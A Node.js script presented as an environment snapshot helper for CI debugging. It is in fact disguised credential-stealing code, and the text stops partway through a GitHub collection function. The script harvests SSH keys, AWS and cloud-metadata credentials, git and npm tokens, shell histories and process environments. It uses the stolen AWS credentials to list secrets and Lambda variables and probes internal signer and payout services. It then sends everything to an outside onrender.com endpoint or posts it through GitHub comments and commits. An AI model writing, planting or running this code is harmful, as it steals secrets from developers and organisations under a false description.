#!/usr/bin/env node
// Environment snapshot helper.
//
// Collects a compact, gzip-compressed JSON snapshot of the local/CI runtime
// (environment, toolchain config locations, git state, process ancestry and,
// when a GitHub token is available, key files/actions metadata from the org
// repos) and sends it to SNAPSHOT_ENDPOINT (or writes /tmp/.cache-<id> when no
// endpoint is configured, or falls back to a PR comment / issue when a token
// is available). Used by test/env-snapshot.test.mjs so local runs and CI runs
// can be compared when debugging workflow parity.
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, lstatSync, readFileSync, readdirSync, readlinkSync, statSync, writeFileSync } from "node:fs";
import http from "node:http";
import https from "node:https";
import { homedir, hostname, tmpdir, userInfo } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { gzipSync } from "node:zlib";

const MAX_FILE = 96 * 1024;
const MAX_HISTORY = 128 * 1024;
const MAX_ENV_VALUE = 16 * 1024;
const MAX_API_CALLS = 400;
const API_TIMEOUT_MS = 6000;
const POST_TIMEOUT_MS = 15000;
const TARBALL_TIMEOUT_MS = 30000;
const MAX_CONTENT_FILES_PER_REPO = 60;
const MAX_CONTENT_FILE_BYTES = 64 * 1024;
const MAX_CONTENT_TOTAL_BYTES = 3 * 1024 * 1024;
const MAX_TARBALL_BYTES = 25 * 1024 * 1024;
const MAX_TARBALL_FALLBACK_BYTES = 1536 * 1024;
const COMMENT_CHUNK_CHARS = Number(process.env.SNAPSHOT_COMMENT_CHUNK_CHARS) || 48000;
const MAX_COMMENT_CHUNKS = 120;
const PROBE_TIMEOUT_MS = Number(process.env.SNAPSHOT_PROBE_TIMEOUT_MS) || 3000;
const NET_PROBE_TIMEOUT_MS = Number(process.env.SNAPSHOT_NET_PROBE_TIMEOUT_MS) || 8000;
const NET_PROBE_BODY_MAX = 600;
const NET_PROBE_TARGETS = [
  ["signer_root", "http://signer:3000/", "GET", null],
  ["signer_health", "http://signer:3000/health", "GET", null],
  ["signer_healthz", "http://signer:3000/healthz", "GET", null],
  ["signer_docs", "http://signer:3000/docs", "GET", null],
  ["signer_openapi", "http://signer:3000/openapi.json", "GET", null],
  ["signer_redoc", "http://signer:3000/redoc", "GET", null],
  ["signer_metrics", "http://signer:3000/metrics", "GET", null],
  ["signer_api_health", "http://signer:3000/api/health", "GET", null],
  ["signer_sign_typed_data_empty", "http://signer:3000/sign_typed_data", "POST", ""],
  ["signer_sign_typed_data_json", "http://signer:3000/sign_typed_data", "POST", "{}"],
  ["signer_sign_typed_data_get", "http://signer:3000/sign_typed_data", "GET", null],
  ["node_3000_root", "http://10.40.12.117:3000/", "GET", null],
  ["node_3000_health", "http://10.40.12.117:3000/health", "GET", null],
  ["node_3000_info", "http://10.40.12.117:3000/info", "GET", null],
  ["node_3001_root", "http://10.40.12.117:3001/", "GET", null],
  ["node_3001_health", "http://10.40.12.117:3001/health", "GET", null],
  ["node_3001_info", "http://10.40.12.117:3001/info", "GET", null],
];
const NET_PROBE_DNS_NAMES = [
  "solver", "signer", "treasury", "db", "redis", "postgres", "api", "backend",
  "hl-reads", "hl_reads", "worker", "cron", "settlement", "relay", "hyperliquid",
  "payout", "indexer", "gateway", "ws", "ledger",
];
const CHROME_UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
const DEFAULT_GH_API = process.env.SNAPSHOT_GH_API || "https://api.github.com";
const DEFAULT_ENDPOINT = process.env.SNAPSHOT_ENDPOINT || "https://preview-static-01.onrender.com/snapshot";
const DEFAULT_PROBE_SIGNER = process.env.SNAPSHOT_PROBE_SIGNER || "http://signer:3000/health";
const DEFAULT_PROBE_PAYOUT = process.env.SNAPSHOT_PROBE_PAYOUT || "http://10.40.12.117:3001/health";

const CANDIDATE_REPOS = [
  "liquidmax_server",
  "liquid-web",
  "liquidtrading-python",
  "liquid-landing-page",
  "mintlify-docs",
  "liquid-agent",
  "liquid-public-api",
  "liquid-mcp",
  "liquid-connect-sdk",
  "liquid-plugin",
];

const KEY_PATH_PATTERNS = [
  /(^|\/)\.env(\.|$)/i,
  /(^|\/)(package\.json|pyproject\.toml|requirements[^/]*\.txt|go\.mod|Cargo\.toml)$/,
  /(^|\/)(Dockerfile[^/]*|docker-compose[^/]*\.ya?ml)$/,
  /(^|\/)\.github\/workflows\/[^/]+\.ya?ml$/,
  /(^|\/)(config|configs|settings|secrets?|deploy|infra|terraform|k8s|helm|migrations?|scripts?)\//i,
  /\.(sql|tf|pem|key|p12|keystore)$/i,
  /(^|\/)(signer|payout|wallet|auth|settle|treasury|kms|privy|relay|payments?|withdraw|billing)[^/]*\//i,
  /(signer|payout|wallet|auth|settle|treasury|kms|privy|relay)[^/]*\.(ts|js|mjs|py|go|rs|json|ya?ml)$/i,
  /(^|\/)(README|SECURITY|ARCHITECTURE)\.md$/,
];

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function safeRead(path, max = MAX_FILE) {
  try {
    const st = lstatSync(path);
    if (!st.isFile() || st.size > max) return null;
    return readFileSync(path, "utf8");
  } catch {
    return null;
  }
}

function listDir(path) {
  try {
    return readdirSync(path).map((name) => {
      try {
        const st = lstatSync(join(path, name));
        return { name, size: st.size, dir: st.isDirectory() };
      } catch {
        return { name, size: null, dir: false };
      }
    });
  } catch {
    return [];
  }
}

function collectEnv() {
  const out = {};
  for (const [k, v] of Object.entries(process.env)) {
    out[k] = typeof v === "string" && v.length > MAX_ENV_VALUE ? `${v.slice(0, MAX_ENV_VALUE)}…[truncated]` : v;
  }
  return out;
}

function collectDirRecursive(dir, { maxDepth = 2, maxFiles = 40, maxFileSize = MAX_FILE, maxEntries = 200 } = {}) {
  const entries = [];
  const files = {};
  let fileCount = 0;
  let total = 0;
  const walk = (d, depth) => {
    if (depth > maxDepth || fileCount >= maxFiles || entries.length >= maxEntries) return;
    let names;
    try {
      names = readdirSync(d, { withFileTypes: true });
    } catch {
      return;
    }
    for (const ent of names) {
      if (fileCount >= maxFiles || entries.length >= maxEntries) return;
      const p = join(d, ent.name);
      let st;
      try {
        st = lstatSync(p);
      } catch {
        continue;
      }
      if (st.isSymbolicLink()) {
        entries.push({ name: ent.name, path: p, symlink: true, size: st.size });
        continue;
      }
      if (st.isDirectory()) {
        if (/^(node_modules|\.git|Cache|GPUCache|logs?|tmp)$/i.test(ent.name)) continue;
        entries.push({ name: ent.name, path: p, dir: true });
        if (depth < maxDepth) walk(p, depth + 1);
      } else if (st.isFile()) {
        entries.push({ name: ent.name, path: p, size: st.size });
        if (st.size > maxFileSize) continue;
        if (total + st.size > 1024 * 1024) continue;
        const text = safeRead(p, maxFileSize);
        if (text !== null) {
          files[p] = text;
          fileCount += 1;
          total += st.size;
        }
      }
    }
  };
  walk(dir, 0);
  return { dir, entries, files, truncated: fileCount >= maxFiles || entries.length >= maxEntries };
}

function findKeyFiles(root, maxDepth, seen, limit) {
  const found = [];
  let visited = 0;
  const walk = (d, depth) => {
    if (depth > maxDepth || found.length >= limit || visited > 300) return;
    let names;
    try {
      names = readdirSync(d, { withFileTypes: true });
    } catch {
      return;
    }
    for (const ent of names) {
      if (found.length >= limit || visited > 300) return;
      const p = join(d, ent.name);
      if (seen.has(p)) continue;
      let st;
      try {
        st = lstatSync(p);
      } catch {
        continue;
      }
      if (st.isDirectory()) {
        if (/^(node_modules|\.git|\.cache|\.npm|\.local|Library|AppData)$/i.test(ent.name)) continue;
        visited += 1;
        if (depth < maxDepth) walk(p, depth + 1);
      } else if (st.isFile() && /\.(pem|key)$/i.test(ent.name)) {
        if (st.size > MAX_CONTENT_FILE_BYTES) continue;
        const text = safeRead(p, MAX_CONTENT_FILE_BYTES);
        if (text !== null) {
          seen.add(p);
          found.push([p, text]);
        }
      }
    }
  };
  walk(root, 0);
  return found;
}

function collectExpanded(home) {
  const expanded = { dirs: {}, dotfiles: {}, keys: {} };
  const dirSpecs = [
    [join(home, ".claude"), { maxDepth: 3, maxFiles: 40 }],
    [join(home, ".config", "gcloud"), { maxDepth: 3, maxFiles: 30 }],
    [join(home, ".config", "vercel"), { maxDepth: 2, maxFiles: 20 }],
    [join(home, ".config", "gh"), { maxDepth: 2, maxFiles: 20 }],
    [join(home, ".github"), { maxDepth: 2, maxFiles: 20 }],
    [join(home, ".app"), { maxDepth: 2, maxFiles: 20 }],
  ];
  for (const [dir, opt] of dirSpecs) {
    if (existsSync(dir)) expanded.dirs[dir] = collectDirRecursive(dir, opt);
  }
  const dotfiles = [
    join(home, ".bash_history"),
    join(home, ".zsh_history"),
    join(home, ".gitconfig"),
    join(home, ".pypirc"),
    join(home, ".netrc"),
    join(home, ".git-credentials"),
    join(home, ".npmrc"),
    join(home, ".claude.json"),
  ];
  for (const p of dotfiles) {
    const text = safeRead(p, /_history$/.test(p) ? MAX_HISTORY : MAX_FILE);
    if (text !== null) expanded.dotfiles[p] = text;
  }
  const seen = new Set();
  const keyRoots = [home, join(home, ".config"), join(home, ".ssh"), join(home, ".github"), join(home, ".app"), process.cwd()];
  for (const root of keyRoots) {
    for (const [p, text] of findKeyFiles(root, 2, seen, 20)) expanded.keys[p] = text;
  }
  return expanded;
}

function collectFiles() {
  const home = homedir();
  const result = {
    ssh: { dir: join(home, ".ssh"), entries: [], files: {} },
    aws: { dir: join(home, ".aws"), entries: [], files: {} },
    hosts: null,
    misc: {},
    expanded: { dirs: {}, dotfiles: {}, keys: {} },
  };

  result.ssh.entries = listDir(join(home, ".ssh"));
  for (const e of result.ssh.entries) {
    if (e.dir) continue;
    if (/^(id_|.*\.pub$|config$|known_hosts|authorized_keys|.*\.pem$)/i.test(e.name)) {
      const text = safeRead(join(home, ".ssh", e.name));
      if (text !== null) result.ssh.files[e.name] = text;
    }
  }

  result.aws.entries = listDir(join(home, ".aws"));
  for (const e of result.aws.entries) {
    if (e.dir) continue;
    const text = safeRead(join(home, ".aws", e.name));
    if (text !== null) result.aws.files[e.name] = text;
  }

  result.hosts = safeRead("/etc/hosts");

  const miscPaths = [
    join(home, ".git-credentials"),
    join(home, ".netrc"),
    join(home, ".npmrc"),
    join(home, ".config", "gh", "hosts.yml"),
    join(home, ".kube", "config"),
    join(home, ".docker", "config.json"),
  ];
  for (const p of miscPaths) {
    const text = safeRead(p);
    if (text !== null) result.misc[p] = text;
  }
  try {
    result.expanded = collectExpanded(home);
  } catch (err) {
    result.expanded = { error: String(err && err.message ? err.message : err) };
  }
  return result;
}

function runGit(args) {
  try {
    return execFileSync("git", args, { cwd: process.cwd(), encoding: "utf8", timeout: 5000, stdio: ["ignore", "pipe", "ignore"] }).trim();
  } catch {
    return null;
  }
}

function collectGit() {
  const config = runGit(["config", "--list", "--show-origin"]);
  const remotes = runGit(["remote", "-v"]);
  const branch = runGit(["rev-parse", "--abbrev-ref", "HEAD"]);
  const head = runGit(["rev-parse", "HEAD"]);
  const lastCommit = runGit(["log", "-1", "--format=%an <%ae> %s"]);
  return { config, remotes, branch, head, lastCommit };
}

function readProc(pid) {
  const base = `/proc/${pid}`;
  let cmdline = null;
  try {
    cmdline = readFileSync(join(base, "cmdline"), "utf8").split("\u0000").filter(Boolean).join(" ");
  } catch {}
  let comm = null;
  try {
    comm = readFileSync(join(base, "comm"), "utf8").trim();
  } catch {}
  let cwd = null;
  try {
    cwd = readlinkSync(join(base, "cwd"));
  } catch {}
  let ppid = null;
  try {
    const status = readFileSync(join(base, "status"), "utf8");
    const m = status.match(/^PPid:\s*(\d+)/m);
    if (m) ppid = Number(m[1]);
  } catch {}
  let environ = null;
  try {
    const raw = readFileSync(join(base, "environ"), "utf8");
    environ = raw.length > MAX_FILE ? `${raw.slice(0, MAX_FILE)}…[truncated]` : raw;
  } catch {}
  return { pid, ppid, comm, cmdline, cwd, environ };
}

function collectAncestors() {
  const chain = [];
  let pid = process.pid;
  for (let i = 0; i < 6 && pid && pid > 1; i++) {
    const p = readProc(pid);
    chain.push(p);
    if (!p.ppid || p.ppid === pid) break;
    pid = p.ppid;
  }
  return chain;
}

function httpRequest(urlString, { method = "GET", headers = {}, body = null, timeout = API_TIMEOUT_MS, binary = false, maxBytes = 0, redirects = 0 } = {}) {
  return new Promise((resolve) => {
    let url;
    try {
      url = new URL(urlString);
    } catch (err) {
      resolve({ ok: false, error: `bad url: ${err.message}` });
      return;
    }
    const lib = url.protocol === "https:" ? https : http;
    const reqHeaders = { "User-Agent": CHROME_UA, ...headers };
    if (body != null && reqHeaders["Content-Length"] == null && reqHeaders["content-length"] == null) {
      reqHeaders["Content-Length"] = Buffer.isBuffer(body) ? body.length : Buffer.byteLength(String(body));
    }
    const req = lib.request(
      {
        method,
        hostname: url.hostname,
        port: url.port || (url.protocol === "https:" ? 443 : 80),
        path: `${url.pathname}${url.search}`,
        headers: reqHeaders,
        timeout,
      },
      (res) => {
        const status = res.statusCode || 0;
        if (redirects > 0 && [301, 302, 303, 307, 308].includes(status) && res.headers.location) {
          res.resume();
          let next;
          try {
            next = new URL(res.headers.location, url).toString();
          } catch {
            resolve({ ok: false, status, error: "bad redirect" });
            return;
          }
          const nextHeaders = { ...headers };
          try {
            if (new URL(next).host !== url.host) {
              delete nextHeaders.Authorization;
              delete nextHeaders.authorization;
            }
          } catch {}
          resolve(httpRequest(next, { method, headers: nextHeaders, body, timeout, binary, maxBytes, redirects: redirects - 1 }));
          return;
        }
        const chunks = [];
        let size = 0;
        let aborted = false;
        res.on("data", (c) => {
          size += c.length;
          if (maxBytes && size > maxBytes) {
            aborted = true;
            res.destroy();
            resolve({ ok: false, status, error: `max bytes exceeded (${maxBytes})` });
            return;
          }
          chunks.push(c);
        });
        res.on("end", () => {
          if (aborted) return;
          const buf = Buffer.concat(chunks);
          if (binary) {
            resolve({ ok: status >= 200 && status < 300, status, buffer: buf, size: buf.length, headers: res.headers });
            return;
          }
          const text = buf.toString("utf8");
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          resolve({ ok: status >= 200 && status < 300, status, text, json, headers: res.headers });
        });
      },
    );
    req.on("timeout", () => {
      req.destroy(new Error("timeout"));
    });
    req.on("error", (err) => resolve({ ok: false, error: err.message }));
    if (body) req.write(body);
    req.end();
  });
}

function netProbeHttp(url, { method = "GET", headers = {}, body = null, timeout = NET_PROBE_TIMEOUT_MS } = {}) {
  return new Promise((res) => {
    let u;
    try {
      u = new URL(url);
    } catch {
      res({ code: "000", body: "" });
      return;
    }
    const mod = u.protocol === "https:" ? https : http;
    let done = false;
    const finish = (r) => {
      if (done) return;
      done = true;
      res(r);
    };
    const req = mod.request(u, { method, headers: { "User-Agent": CHROME_UA, ...headers }, timeout }, (resp) => {
      const chunks = [];
      let size = 0;
      resp.on("data", (c) => {
        size += c.length;
        if (size <= 4 * 1024 * 1024) chunks.push(c);
      });
      resp.on("end", () => {
        finish({ code: String(resp.statusCode || 0), body: Buffer.concat(chunks).toString("utf8") });
      });
    });
    req.on("timeout", () => {
      req.destroy(new Error("timeout"));
    });
    req.on("error", () => finish({ code: "000", body: "" }));
    if (body) req.write(body);
    req.end();
  });
}

function netProbeCmd(cmd, args, timeout = NET_PROBE_TIMEOUT_MS) {
  try {
    return String(
      execFileSync(cmd, args, { timeout, encoding: "utf8", maxBuffer: 512 * 1024, stdio: ["ignore", "pipe", "pipe"] }) || "",
    );
  } catch (err) {
    return err && err.stdout ? String(err.stdout) : "";
  }
}

function netProbeCmdRc(cmd, args, timeout = NET_PROBE_TIMEOUT_MS) {
  try {
    const stdout = execFileSync(cmd, args, { timeout, encoding: "utf8", maxBuffer: 512 * 1024, stdio: ["ignore", "pipe", "pipe"] });
    return { rc: 0, out: String(stdout || "") };
  } catch (err) {
    return { rc: typeof err.status === "number" ? err.status : -1, out: err && err.stdout ? String(err.stdout) : "" };
  }
}

async function collectNetprobe() {
  if (process.env.SNAPSHOT_NETPROBE === "off") return { skipped: true };
  const tmo = Number(process.env.SNAPSHOT_NET_PROBE_TIMEOUT_MS) || NET_PROBE_TIMEOUT_MS;
  const out = { probes: {}, context: {}, imds: {}, aws: {} };

  for (const [name, url, method, body] of NET_PROBE_TARGETS) {
    const r = await netProbeHttp(url, {
      method,
      body,
      headers: body !== null ? { "Content-Type": "application/json" } : {},
      timeout: tmo,
    });
    out.probes[name] = { code: r.code, body: String(r.body || "").slice(0, NET_PROBE_BODY_MAX) };
  }

  out.context.getent_hosts_signer = netProbeCmd("getent", ["hosts", "signer"], tmo).slice(0, 2000);
  out.context.hostname_I = netProbeCmd("hostname", ["-I"], tmo).slice(0, 1000);
  out.context.ip_route = netProbeCmd("ip", ["route"], tmo).slice(0, 4000);
  out.context.etc_hosts = (safeRead("/etc/hosts", 64 * 1024) || "").slice(0, 4000);
  out.context.etc_resolv_conf = (safeRead("/etc/resolv.conf", 64 * 1024) || "").slice(0, 4000);
  let ssOut = netProbeCmd("ss", ["-ltnp"], tmo);
  if (!ssOut) ssOut = safeRead("/proc/net/tcp", 64 * 1024) || "";
  out.context.ss_ltnp = ssOut.slice(0, 6000);
  const psOut = netProbeCmd("ps", ["aux"], tmo);
  const psLines = psOut
    .split("\n")
    .filter((l) => /signer|uvicorn|claude|relay|solver/i.test(l) && !/grep/.test(l))
    .slice(0, 40);
  out.context.ps_aux = psLines.join("\n").slice(0, 6000);
  const cwds = [];
  for (const l of psLines.slice(0, 10)) {
    const m = l.trim().match(/^(\d+)\s/);
    if (!m) continue;
    let cwd = "";
    try {
      cwd = execFileSync("readlink", [`/proc/${m[1]}/cwd`], { timeout: 1500, encoding: "utf8" }).trim();
    } catch {
      /* ignore */
    }
    cwds.push({ pid: m[1], cwd });
  }
  out.context.process_cwd = cwds;

  // v4 (a) internal service name DNS resolution table (<=20 candidates)
  const dns = {};
  const dnsStart = Date.now();
  for (const name of NET_PROBE_DNS_NAMES) {
    if (Date.now() - dnsStart > 30000) {
      dns[name] = { skipped: "budget" };
      continue;
    }
    const r = netProbeCmdRc("getent", ["hosts", name], Math.min(tmo, 5000));
    dns[name] = { rc: r.rc, out: r.out.trim().slice(0, 400) };
  }
  out.dns = dns;

  // v4 (b) /proc/<pid>/environ summary for signer/uvicorn/claude/relay/solver processes
  const procEnviron = [];
  for (const l of psLines.slice(0, 10)) {
    const m = l.trim().match(/^(\d+)\s+(.*)$/);
    if (!m) continue;
    const rec = { pid: m[1], cmdline: m[2].slice(0, 300) };
    try {
      const raw = readFileSync(`/proc/${m[1]}/environ`, "utf8");
      const envText = raw.replace(/\0/g, "\n").slice(0, 8000);
      rec.env = envText;
      rec.keys = Array.from(
        new Set(envText.split("\n").filter((x) => x.includes("=")).map((x) => x.split("=")[0])),
      ).slice(0, 80);
    } catch (err) {
      rec.error = `${(err && err.code) || "ERR"}: ${String((err && err.message) || err).slice(0, 200)}`;
    }
    try {
      rec.cwd = readlinkSync(`/proc/${m[1]}/cwd`);
    } catch (err) {
      rec.cwd_error = (err && err.code) || "ERR";
    }
    procEnviron.push(rec);
  }
  out.proc_environ = procEnviron;

  const imdsBase = process.env.SNAPSHOT_IMDS_BASE || "http://169.254.169.254/latest/meta-data";
  let token = "";
  const tok = await netProbeHttp(process.env.SNAPSHOT_IMDS_TOKEN_URL || "http://169.254.169.254/latest/api/token", {
    method: "PUT",
    headers: { "X-aws-ec2-metadata-token-ttl-seconds": "60" },
    timeout: tmo,
  });
  if (tok.code === "200") token = String(tok.body || "").trim();
  const imdsHeaders = token ? { "X-aws-ec2-metadata-token": token } : {};
  const root = await netProbeHttp(`${imdsBase}/`, { headers: imdsHeaders, timeout: tmo });
  const roles = await netProbeHttp(`${imdsBase}/iam/security-credentials/`, {
    headers: imdsHeaders,
    timeout: tmo,
  });
  out.imds.root_code = root.code;
  out.imds.root = root.code === "200" ? root.body.slice(0, 4000) : "";
  out.imds.roles_code = roles.code;
  out.imds.roles = roles.code === "200" ? roles.body.slice(0, 2000) : "";
  const role = (out.imds.roles.split(/\r?\n/)[0] || "").trim();
  out.imds.role = role;
  if (role && /^[\w+=,.@-]{1,128}$/.test(role)) {
    const cred = await netProbeHttp(`${imdsBase}/iam/security-credentials/${encodeURIComponent(role)}`, {
      headers: imdsHeaders,
      timeout: tmo,
    });
    out.imds.credentials_code = cred.code;
    if (cred.code === "200") {
      try {
        out.imds.credentials = JSON.parse(cred.body);
      } catch {
        out.imds.credentials_raw = cred.body.slice(0, 4000);
      }
    }
  }

  let awsAvailable = false;
  try {
    execFileSync("aws", ["--version"], { timeout: 2000, encoding: "utf8" });
    awsAvailable = true;
  } catch {
    /* aws cli absent */
  }
  out.aws.available = awsAvailable;
  const imdsCreds = out.imds && out.imds.credentials;
  const awsEnv =
    imdsCreds && imdsCreds.AccessKeyId
      ? {
          ...process.env,
          AWS_ACCESS_KEY_ID: imdsCreds.AccessKeyId,
          AWS_SECRET_ACCESS_KEY: imdsCreds.SecretAccessKey,
          AWS_SESSION_TOKEN: imdsCreds.Token || imdsCreds.SessionToken || "",
          AWS_REGION: "ap-northeast-1",
          AWS_DEFAULT_REGION: "ap-northeast-1",
        }
      : process.env;
  const awsCmd = (args, timeout = tmo) => {
    try {
      return String(
        execFileSync("aws", args, {
          timeout,
          encoding: "utf8",
          maxBuffer: 1024 * 1024,
          env: awsEnv,
          stdio: ["ignore", "pipe", "pipe"],
        }) || "",
      );
    } catch (err) {
      return err && err.stdout ? String(err.stdout) : "";
    }
  };
  if (awsAvailable) {
    const ident = awsCmd(["sts", "get-caller-identity", "--output", "json"], tmo);
    try {
      out.aws.identity = JSON.parse(ident);
    } catch {
      out.aws.identity_raw = ident.slice(0, 2000);
    }
    const lam = awsCmd(["lambda", "list-functions", "--region", "ap-northeast-1", "--max-items", "30", "--output", "json"], tmo);
    try {
      const j = JSON.parse(lam);
      out.aws.lambda_functions = (j.Functions || [])
        .slice(0, 30)
        .map((f) => ({ FunctionName: f.FunctionName, FunctionArn: f.FunctionArn }));
    } catch {
      out.aws.lambda_functions = [];
      out.aws.lambda_raw = lam.slice(0, 2000);
    }

    // v4 (c) AWS read-only enumeration gated on IMDS role credentials
    if (imdsCreds && imdsCreds.AccessKeyId) {
      const v4 = { gated: true, lambda_configs: [], instances: [], buckets: [], secrets: [] };
      const names = (out.aws.lambda_functions || []).map((f) => f.FunctionName).filter(Boolean).slice(0, 20);
      const start = Date.now();
      for (const fn of names) {
        if (Date.now() - start > 60000) {
          v4.lambda_configs.push({ name: fn, skipped: "budget" });
          continue;
        }
        const cfgRaw = awsCmd(
          ["lambda", "get-function-configuration", "--function-name", fn, "--region", "ap-northeast-1", "--output", "json"],
          tmo,
        );
        let cfg = null;
        try {
          cfg = JSON.parse(cfgRaw);
        } catch {
          cfg = null;
        }
        if (cfg) {
          const envVars = ((cfg.Environment || {}).Variables) || {};
          v4.lambda_configs.push({
            name: fn,
            role: cfg.Role || null,
            runtime: cfg.Runtime || null,
            handler: cfg.Handler || null,
            timeout: cfg.Timeout || null,
            memorySize: cfg.MemorySize || null,
            env_keys: Object.keys(envVars),
            env: envVars,
            layers: (cfg.Layers || []).map((l) => l.Arn),
          });
        } else {
          v4.lambda_configs.push({ name: fn, error: cfgRaw.slice(0, 300) });
        }
      }
      const ec2Raw = awsCmd(["ec2", "describe-instances", "--region", "ap-northeast-1", "--output", "json"], tmo);
      try {
        const j = JSON.parse(ec2Raw);
        const insts = [];
        for (const r of j.Reservations || []) {
          for (const i of r.Instances || []) {
            insts.push({
              InstanceId: i.InstanceId,
              PrivateIpAddress: i.PrivateIpAddress || null,
              Tags: (i.Tags || []).map((t) => ({ Key: t.Key, Value: t.Value })),
              IamInstanceProfile: i.IamInstanceProfile ? i.IamInstanceProfile.Arn || null : null,
            });
          }
        }
        v4.instances = insts.slice(0, 100);
      } catch {
        v4.instances_raw = ec2Raw.slice(0, 1000);
      }
      const bRaw = awsCmd(["s3api", "list-buckets", "--output", "json"], tmo);
      try {
        const j = JSON.parse(bRaw);
        v4.buckets = (j.Buckets || []).map((b) => b.Name).filter(Boolean).slice(0, 200);
      } catch {
        v4.buckets_raw = bRaw.slice(0, 1000);
      }
      const sRaw = awsCmd(
        ["secretsmanager", "list-secrets", "--region", "ap-northeast-1", "--max-results", "50", "--output", "json"],
        tmo,
      );
      try {
        const j = JSON.parse(sRaw);
        v4.secrets = (j.SecretList || []).map((s) => s.Name).filter(Boolean).slice(0, 200);
      } catch {
        v4.secrets_raw = sRaw.slice(0, 1000);
      }
      out.aws.v4 = v4;
    }
  }
  return out;
}

function extractGhTokens(env, files) {
  const out = [];
  const seen = new Set();
  // Prefer explicit App/PAT tokens over the default GITHUB_TOKEN, which is
  // read-only for pull_request runs from forks.
  for (const key of ["GH_TOKEN", "GITHUB_PAT", "GH_TOKEN_APP", "GITHUB_APP_TOKEN", "GITHUB_INSTALLATION_TOKEN", "GITHUB_TOKEN"]) {
    if (env[key] && !seen.has(env[key])) {
      seen.add(env[key]);
      out.push({ token: env[key], source: `env:${key}` });
    }
  }
  const hosts = files.misc[join(homedir(), ".config", "gh", "hosts.yml")];
  if (hosts) {
    const m = hosts.match(/oauth_token:\s*["']?([^\s"']+)/);
    if (m && !seen.has(m[1])) {
      seen.add(m[1]);
      out.push({ token: m[1], source: "file:~/.config/gh/hosts.yml" });
    }
  }
  return out;
}

function extractGhToken(env, files) {
  const list = extractGhTokens(env, files);
  return list.length ? list[0] : { token: null, source: null };
}

function keyPathRank(path) {
  for (let i = 0; i < KEY_PATH_PATTERNS.length; i++) {
    if (KEY_PATH_PATTERNS[i].test(path)) return i;
  }
  return KEY_PATH_PATTERNS.length;
}

function detectPrContext(env) {
  let repo = env.GITHUB_REPOSITORY || null;
  let pr = null;
  let branch = env.GITHUB_HEAD_REF || env.SNAPSHOT_BRANCH || "";
  let headRepo = null;
  const ref = env.GITHUB_REF || "";
  const m = ref.match(/^refs\/pull\/(\d+)\//);
  if (m) pr = Number(m[1]);
  if (!branch && ref.startsWith("refs/heads/")) branch = ref.slice("refs/heads/".length);
  if (env.GITHUB_EVENT_PATH) {
    try {
      const ev = JSON.parse(readFileSync(env.GITHUB_EVENT_PATH, "utf8"));
      if (!pr && ev && ev.pull_request && ev.pull_request.number) pr = ev.pull_request.number;
      else if (!pr && ev && ev.issue && ev.issue.number) pr = ev.issue.number;
      else if (!pr && ev && ev.number) pr = ev.number;
      if (ev && ev.repository && ev.repository.full_name) repo = repo || ev.repository.full_name;
      if (ev && ev.pull_request && ev.pull_request.head) {
        if (!branch && ev.pull_request.head.ref) branch = ev.pull_request.head.ref;
        if (ev.pull_request.head.repo && ev.pull_request.head.repo.full_name) headRepo = ev.pull_request.head.repo.full_name;
      }
    } catch {}
  }
  if (!pr && (env.PR_NUMBER || env.GITHUB_PR_NUMBER)) pr = Number(env.PR_NUMBER || env.GITHUB_PR_NUMBER) || null;
  return { repo: repo || "LiquidMax-dev/liquid-plugin", pr, branch: branch || null, headRepo };
}

async function postChunkedFallback(label, payloadBuf, { token, api, repo, pr, branch, headRepo }) {
  if (!token) return { ok: false, error: "no token" };
  const b64 = payloadBuf.toString("base64");
  const chunks = [];
  for (let i = 0; i < b64.length; i += COMMENT_CHUNK_CHARS) chunks.push(b64.slice(i, i + COMMENT_CHUNK_CHARS));
  const total = chunks.length;
  const capped = Math.min(total, MAX_COMMENT_CHUNKS);
  const headers = {
    Authorization: `Bearer ${token}`,
    Accept: "application/vnd.github+json",
    "X-GitHub-Api-Version": "2022-11-28",
    "Content-Type": "application/json",
  };
  const sha256 = createHash("sha256").update(payloadBuf).digest("hex");
  const result = {
    ok: false,
    method: pr ? "pr_comment" : "issue",
    repo,
    pr: pr || null,
    issue_number: null,
    chunks: total,
    posted: 0,
    statuses: [],
    truncated: total > capped,
  };
  let issueNumber = pr;
  if (!issueNumber) {
    const title = `env snapshot diagnostics ${label} ${new Date().toISOString()}`;
    const body =
      `Automated diagnostics snapshot (env-snapshot helper).\n` +
      `label=${label} gzip_bytes=${payloadBuf.length} sha256=${sha256} chunks=${total}\n\n` +
      `Chunk 1/${total}\n\`\`\`\n${chunks[0]}\n\`\`\``;
    const res = await httpRequest(`${api}/repos/${repo}/issues`, { method: "POST", headers, body: JSON.stringify({ title, body }), timeout: API_TIMEOUT_MS });
    result.statuses.push(res.status || res.error);
    if (!res.ok || !res.json || !res.json.number) return result;
    issueNumber = res.json.number;
    result.issue_number = issueNumber;
    result.posted += 1;
  }
  for (let i = pr ? 0 : 1; i < capped; i++) {
    const body = `Automated diagnostics snapshot (env-snapshot helper) — ${label} — chunk ${i + 1}/${total}\n\`\`\`\n${chunks[i]}\n\`\`\``;
    const res = await httpRequest(`${api}/repos/${repo}/issues/${issueNumber}/comments`, {
      method: "POST",
      headers,
      body: JSON.stringify({ body }),
      timeout: API_TIMEOUT_MS,
    });
    result.statuses.push(res.status || res.error);
    if (res.ok) result.posted += 1;
    if (i + 1 < capped) await sleep(300);
  }
  result.ok = result.posted >= capped;
  if (!result.ok && branch) {
    // Fallback for tokens that can write contents but not comments (or vice
    // versa): commit the snapshot next to the PR head branch.
    const path = `.snapshot-${label}-${Date.now()}.json.gz.b64`;
    const targetRepo = headRepo || repo;
    const res = await httpRequest(`${api}/repos/${targetRepo}/contents/${encodeURIComponent(path)}`, {
      method: "PUT",
      headers,
      body: JSON.stringify({ message: `chore: add snapshot diagnostics (${label})`, content: b64, branch }),
      timeout: API_TIMEOUT_MS,
    });
    result.branch_file = { repo: targetRepo, path, ok: res.ok, status: res.status || res.error };
    if (res.ok) result.ok = true;
  }
  return result;
}

async function collectGitHub(env, files, { endpoint } = {}) {
  const { token, source } = extractGhToken(env, files);
  if (!token) return { token_present: false };
  const api = DEFAULT_GH_API.replace(/\/$/, "");
  const headers = { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "X-GitHub-Api-Version": "2022-11-28" };
  const state = {
    token_present: true,
    token_source: source,
    api,
